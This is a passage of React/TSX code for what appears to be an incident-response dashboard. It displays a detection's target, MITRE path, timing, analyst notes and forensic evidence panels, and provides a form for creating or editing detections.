                                        <span className="px-3 py-1.5 rounded-md text-xs bg-slate-800/80 text-blue-400 border border-slate-700/50 capitalize">
                                            {selectedDoc.detectionType.replace(/_/g, ' ')}
                                        </span>
                                    </div>
                                    <h1 className="text-3xl font-bold mb-3 text-white">{selectedDoc.name}</h1>
                                    <p className="text-slate-300 leading-relaxed">{selectedDoc.description || 'No description provided.'}</p>
                                </div>
                                <div className="flex gap-2 flex-shrink-0">
                                    <Button
                                        size="sm"
                                        onClick={() => openModal('create', selectedDoc._id)}
                                        className="bg-emerald-500/20 hover:bg-emerald-500/30 border border-emerald-500/30 text-emerald-300"
                                    >
                                        + Child
                                    </Button>
                                    <Button
                                        size="sm"
                                        variant="outline"
                                        onClick={() => openModal('edit', selectedDoc._id)}
                                        className="bg-emerald-500/20 hover:bg-emerald-500/30 border border-emerald-500/30 text-emerald-300"
                                    >
                                        Edit
                                    </Button>
                                    <Button
                                        size="sm"
                                        variant="destructive"
                                        onClick={() => deleteNode(selectedDoc._id)}
                                        className="bg-red-500 hover:bg-red-500/30 border border-red-500 text-white"
                                    >
                                        Delete
                                    </Button>
                                </div>
                            </div>
                        </div>

                        <div className="grid grid-cols-1 md:grid-cols-3 gap-4 mb-6">
                            <div className="bg-white/5 p-5 rounded-lg border border-white/10 shadow-lg backdrop-blur-sm hover:bg-white/7 transition-colors">
                                <div className="text-xs text-gray-400 mb-3 uppercase tracking-wider font-semibold">Context</div>
                                <div className="space-y-2.5">
                                    <div className="text-sm">
                                        <span className="text-gray-400 font-medium">Target:</span>
                                        <span className="ml-2 text-slate-200 font-mono">{selectedDoc.target || 'N/A'}</span>
                                    </div>
                                    <div className="text-sm">
                                        <span className="text-gray-400 font-medium">IP:</span>
                                        <span className="ml-2 text-slate-200 font-mono">{selectedDoc.ip || 'N/A'}</span>
                                    </div>
                                    <div className="text-sm">
                                        <span className="text-gray-400 font-medium">Host:</span>
                                        <span className="ml-2 text-slate-200 font-mono">{selectedDoc.machine_name || 'N/A'}</span>
                                    </div>
                                </div>
                            </div>
                            <div className="bg-white/5 p-5 rounded-lg border border-white/10 shadow-lg backdrop-blur-sm hover:bg-white/7 transition-colors">
                                <div className="text-xs text-gray-400 mb-3 uppercase tracking-wider font-semibold">Classification</div>
                                <div className="space-y-2.5">
                                    <div className="text-sm">
                                        <span className="text-gray-400 font-medium">Type:</span>
                                        <span className="ml-2 text-slate-200 capitalize">{selectedDoc.detectionType.replace(/_/g, ' ')}</span>
                                    </div>
                                    <div className="text-sm">
                                        <span className="text-gray-400 font-medium">Path:</span>
                                        <span className="ml-2 text-slate-200 font-mono text-xs break-all">{selectedDoc.path_name}</span>
                                    </div>
                                </div>
                            </div>
                            <div className="bg-white/5 p-5 rounded-lg border border-white/10 shadow-lg backdrop-blur-sm hover:bg-white/7 transition-colors">
                                <div className="text-xs text-gray-400 mb-3 uppercase tracking-wider font-semibold">Timing</div>
                                <div className="space-y-2.5">
                                    <div className="text-sm">
                                        <span className="text-gray-400 font-medium">Detected:</span>
                                        <div className="mt-1 text-slate-200 text-xs">
                                            {selectedDoc.timeline ? new Date(selectedDoc.timeline).toLocaleString() : 'Unknown'}
                                        </div>
                                    </div>
                                    <div className="text-sm">
                                        <span className="text-gray-400 font-medium">Updated:</span>
                                        <div className="mt-1 text-slate-200 text-xs">
                                            {new Date(selectedDoc.updatedAt).toLocaleString()}
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>

                        {selectedDoc.notes && (
                            <div className="bg-gradient-to-r from-yellow-500/10 to-yellow-500/5 border-l-4 border-yellow-500/70 p-5 rounded-lg mb-6 shadow-lg">
                                <div className="text-xs text-yellow-400 mb-3 uppercase font-bold tracking-wider flex items-center gap-2">
                                    <span>📝</span>
                                    Investigation Notes
                                </div>
                                <div className="text-sm text-slate-200 whitespace-pre-wrap leading-relaxed">{selectedDoc.notes}</div>
                            </div>
                        )}

                        <div className="mb-4">
                            <h3 className="text-xl font-bold mb-4 pb-2 border-b border-white/10 flex items-center gap-2">
                                <span>🔍</span>
                                Forensic Evidence
                            </h3>
                        </div>
                        <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
                            <div className="bg-[#0a0a0f] p-4 rounded-lg border border-gray-800/50 shadow-lg">
                                <div className="text-xs text-gray-400 mb-3 uppercase tracking-wider font-semibold flex items-center gap-2">
                                    <span className="text-green-400">⚡</span>
                                    Executed Commands
                                </div>
                                <ScrollArea className="h-40">
                                    {selectedDoc.evidence?.commands && selectedDoc.evidence.commands.length > 0 ? (
                                        <div className="space-y-1.5">
                                            {selectedDoc.evidence.commands.map((cmd, i) => (
                                                <div key={i} className="text-xs font-mono text-green-400/90 py-2 px-3 bg-black/30 rounded border-b border-gray-900/50 hover:bg-black/50 transition-colors">
                                                    <span className="text-blue-400/80 mr-2 select-none">$</span>
                                                    <span className="break-all">{cmd}</span>
                                                </div>
                                            ))}
                                        </div>
                                    ) : (
                                        <div className="text-gray-600 text-xs italic py-8 text-center">No commands recorded.</div>
                                    )}
                                </ScrollArea>
                            </div>
                            <div className="bg-[#0a0a0f] p-4 rounded-lg border border-gray-800/50 shadow-lg">
                                <div className="text-xs text-gray-400 mb-3 uppercase tracking-wider font-semibold flex items-center gap-2">
                                    <span className="text-cyan-400">📋</span>
                                    Raw Logs
                                </div>
                                <ScrollArea className="h-40">
                                    {selectedDoc.evidence?.logs && selectedDoc.evidence.logs.length > 0 ? (
                                        <div className="space-y-1.5">
                                            {selectedDoc.evidence.logs.map((log, i) => (
                                                <div key={i} className="text-xs font-mono text-cyan-400/90 py-2 px-3 bg-black/30 rounded border-b border-gray-900/50 hover:bg-black/50 transition-colors">
                                                    <span className="text-blue-400/80 mr-2 select-none">LOG</span>
                                                    <span className="break-all">{log}</span>
                                                </div>
                                            ))}
                                        </div>
                                    ) : (
                                        <div className="text-gray-600 text-xs italic py-8 text-center">No logs recorded.</div>
                                    )}
                                </ScrollArea>
                            </div>
                            <div className="bg-[#0a0a0f] p-4 rounded-lg border border-gray-800/50 shadow-lg">
                                <div className="text-xs text-gray-400 mb-3 uppercase tracking-wider font-semibold flex items-center gap-2">
                                    <span className="text-orange-400">📁</span>
                                    File Artifacts
                                </div>
                                <ScrollArea className="h-40">
                                    {selectedDoc.evidence?.files && selectedDoc.evidence.files.length > 0 ? (
                                        <div className="space-y-1.5">
                                            {selectedDoc.evidence.files.map((file, i) => (
                                                <div key={i} className="text-xs font-mono text-orange-400/90 py-2 px-3 bg-black/30 rounded border-b border-gray-900/50 hover:bg-black/50 transition-colors break-all">
                                                    {file}
                                                </div>
                                            ))}
                                        </div>
                                    ) : (
                                        <div className="text-gray-600 text-xs italic py-8 text-center">No files recorded.</div>
                                    )}
                                </ScrollArea>
                            </div>
                            <div className="bg-[#0a0a0f] p-4 rounded-lg border border-gray-800/50 shadow-lg">
                                <div className="text-xs text-gray-400 mb-3 uppercase tracking-wider font-semibold flex items-center gap-2">
                                    <span className="text-purple-400">🌐</span>
                                    Network Activity
                                </div>
                                <ScrollArea className="h-40">
                                    {selectedDoc.evidence?.network?.domains && selectedDoc.evidence.network.domains.length > 0 ? (
                                        <div className="space-y-1.5">
                                            {selectedDoc.evidence.network.domains.map((domain, i) => (
                                                <div key={i} className="text-xs font-mono text-purple-400/90 py-2 px-3 bg-black/30 rounded border-b border-gray-900/50 hover:bg-black/50 transition-colors break-all">
                                                    {domain}
                                                </div>
                                            ))}
                                        </div>
                                    ) : (
                                        <div className="text-gray-600 text-xs italic py-8 text-center">No network activity recorded.</div>
                                    )}
                                </ScrollArea>
                            </div>
                        </div>
                    </>
                ) : (
                    <div className="flex flex-col items-center justify-center h-full text-gray-500 py-20">
                        <div className="text-7xl mb-6 opacity-50 animate-pulse">🛡️</div>
                        <h2 className="text-2xl font-semibold mb-3 text-gray-400">No Detection Selected</h2>
                        <p className="text-gray-600 text-sm">Select a node from the tree to view details and forensic evidence.</p>
                        <div className="mt-6 flex gap-2 text-xs text-gray-700">
                            <span>💡</span>
                            <span>Tip: Click on any detection node to explore its details</span>
                        </div>
                    </div>
                )}
            </div>

            {/* Modal */}
            <C2Dialog open={modalOpen} onOpenChange={setModalOpen}>
                <C2DialogContent className="max-w-3xl max-h-[90vh] overflow-y-auto bg-gradient-to-br from-[#1e293b] to-[#0f172a] border-white/10 text-slate-100 shadow-2xl">
                    <DialogHeader className="pb-4 border-b border-white/10">
                        <DialogTitle className="text-2xl font-bold text-white">
                            {modalMode === 'create' ? (parentId ? '➕ Add Sub-Detection' : '➕ Create Root Incident') : '✏️ Edit Incident Details'}
                        </DialogTitle>
                    </DialogHeader>
                    <form onSubmit={handleFormSubmit} className="space-y-6 mt-6">
                        <div>
                            <Label className="text-sm font-semibold mb-2 block">Detection Name *</Label>
                            <Input
                                value={formData.name}
                                onChange={(e) => setFormData({ ...formData, name: e.target.value })}
                                placeholder="e.g. Cobalt Strike Beacon"
                                required
                                className="bg-[#0f172a] border-white/20 focus:border-emerald-500/50 focus:ring-emerald-500/20"
                            />
                        </div>

                        <div className="grid grid-cols-1 md:grid-cols-3 gap-4">
                            <div>
                                <Label>MITRE Path</Label>
                                <Input
                                    value={formData.path_name}
                                    onChange={(e) => setFormData({ ...formData, path_name: e.target.value })}
                                    placeholder="tactic/technique"
                                    required
                                    className="bg-[#0f172a] border-white/20"
                                />
                            </div>
                            <div>
                                <Label>Type</Label>
                                <Select
                                    value={formData.detectionType}
                                    onValueChange={(value: any) => setFormData({ ...formData, detectionType: value })}
                                >
                                    <SelectTrigger className="bg-[#0f172a] border-white/20">
                                        <SelectValue />
                                    </SelectTrigger>
                                    <SelectContent>
                                        <SelectItem value="other">Other</SelectItem>
                                        <SelectItem value="c2_beacon">C2 Beacon</SelectItem>
                                        <SelectItem value="data_exfiltration">Data Exfiltration</SelectItem>
                                        <SelectItem value="lateral_movement">Lateral Movement</SelectItem>
                                        <SelectItem value="privilege_escalation">Privilege Escalation</SelectItem>
                                        <SelectItem value="persistence">Persistence</SelectItem>
                                    </SelectContent>
                                </Select>
                            </div>
                            <div>
                                <Label>Severity</Label>
                                <Select
                                    value={formData.severity}
                                    onValueChange={(value: any) => setFormData({ ...formData, severity: value })}
                                >
                                    <SelectTrigger className="bg-[#0f172a] border-white/20">
                                        <SelectValue />
                                    </SelectTrigger>
                                    <SelectContent>
                                        <SelectItem value="low">Low</SelectItem>
                                        <SelectItem value="medium">Medium</SelectItem>
                                        <SelectItem value="high">High</SelectItem>
                                        <SelectItem value="critical">Critical</SelectItem>
                                    </SelectContent>
                                </Select>
                            </div>
                        </div>

                        <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-4 gap-4">
                            <div>
                                <Label>Target System</Label>
                                <Input
                                    value={formData.target}
                                    onChange={(e) => setFormData({ ...formData, target: e.target.value })}
                                    placeholder="Hostname"
                                    className="bg-[#0f172a] border-white/20"
                                />
                            </div>
                            <div>
                                <Label>IP Address</Label>
                                <Input
                                    value={formData.ip}
                                    onChange={(e) => setFormData({ ...formData, ip: e.target.value })}
                                    placeholder="0.0.0.0"
                                    className="bg-[#0f172a] border-white/20"
                                />
                            </div>
                            <div>
                                <Label>Machine ID</Label>
                                <Input
                                    value={formData.machine_name}
                                    onChange={(e) => setFormData({ ...formData, machine_name: e.target.value })}
                                    placeholder="ID-001"
                                    className="bg-[#0f172a] border-white/20"
                                />
                            </div>
                            <div>
                                <Label>Status</Label>
                                <Select
                                    value={formData.status}
                                    onValueChange={(value: any) => setFormData({ ...formData, status: value })}
                                >
                                    <SelectTrigger className="bg-[#0f172a] border-white/20">
                                        <SelectValue />
                                    </SelectTrigger>
                                    <SelectContent>
                                        <SelectItem value="open">Open</SelectItem>
                                        <SelectItem value="investigating">Investigating</SelectItem>
                                        <SelectItem value="resolved">Resolved</SelectItem>
                                        <SelectItem value="closed">Closed</SelectItem>
                                    </SelectContent>
                                </Select>
                            </div>
                        </div>

                        <div>
                            <Label className="text-sm font-semibold mb-2 block">Description</Label>
                            <Textarea
                                value={formData.description}
                                onChange={(e) => setFormData({ ...formData, description: e.target.value })}
                                className="bg-[#0f172a] border-white/20 focus:border-emerald-500/50 focus:ring-emerald-500/20"
                                rows={3}
                                placeholder="Detailed description of the detection..."
                            />
                        </div>

                        <div>
                            <Label className="text-sm font-semibold mb-2 text-yellow-400 flex items-center gap-2">
                                <span>📝</span>
                                Investigation Notes
                            </Label>
                            <Textarea
                                value={formData.notes}
                                onChange={(e) => setFormData({ ...formData, notes: e.target.value })}
                                placeholder="Internal analyst notes, hypotheses, or tracking info..."
                                className="bg-[#0f172a] border-yellow-500/30 focus:border-yellow-500/50 focus:ring-yellow-500/20"
                                rows={2}
                            />
                        </div>

                        <div className="bg-black/50 p-5 rounded-lg border border-white/10 shadow-lg">
                            <Label className="text-blue-400 mb-4 text-sm font-semibold flex items-center gap-2">
                                <span>🔍</span>
                                Evidence Data (One entry per line)
                            </Label>
                            <div className="grid grid-cols-1 lg:grid-cols-2 gap-4">
                                <div>
                                    <Label className="text-xs">Commands Executed</Label>
                                    <Textarea
                                        value={formData.evidence_commands}
                                        onChange={(e) => setFormData({ ...formData, evidence_commands: e.target.value })}
                                        placeholder="cmd.exe /c ..."
                                        className="bg-[#0f172a] border-white/20 font-mono text-xs"
                                        rows={3}
                                    />
                                </div>
                                <div>
                                    <Label className="text-xs">Raw Logs</Label>
                                    <Textarea
                                        value={formData.evidence_logs}
                                        onChange={(e) => setFormData({ ...formData, evidence_logs: e.target.value })}
                                        placeholder="Event ID 4688..."
                                        className="bg-[#0f172a] border-white/20 font-mono text-xs"
                                        rows={3}
                                    />
                                </div>
                                <div>
                                    <Label className="text-xs">Files Touched</Label>
                                    <Textarea
                                        value={formData.evidence_files}
                                        onChange={(e) => setFormData({ ...formData, evidence_files: e.target.value })}
                                        placeholder="C:\Windows\Temp\..."
                                        className="bg-[#0f172a] border-white/20 font-mono text-xs"
                                        rows={3}
                                    />
                                </div>
                                <div>
                                    <Label className="text-xs">Network Domains/IPs</Label>
                                    <Textarea
                                        value={formData.evidence_domains}
                                        onChange={(e) => setFormData({ ...formData, evidence_domains: e.target.value })}
                                        placeholder="malicious.com"
                                        className="bg-[#0f172a] border-white/20 font-mono text-xs"
                                        rows={3}
                                    />
                                </div>
                            </div>
                        </div>

                        <div className="flex justify-end gap-3 pt-6 border-t border-white/10">
                            <Button
                                type="button"
                                variant="outline"
                                onClick={closeModal}
                                className="bg-emerald-500/20 hover:bg-emerald-500/30 border border-emerald-500/30 text-emerald-300"
                            >
                                Cancel
                            </Button>
                            <Button
                                type="submit"
                                className="bg-emerald-500/20 hover:bg-emerald-500/30 border border-emerald-500/30 text-emerald-300"
                            >
                                {modalMode === 'create' ? 'Create Detection' : 'Save Changes'}
                            </Button>
                        </div>
                    </form>
                </C2DialogContent>
            </C2Dialog>
        </div>
    );
};

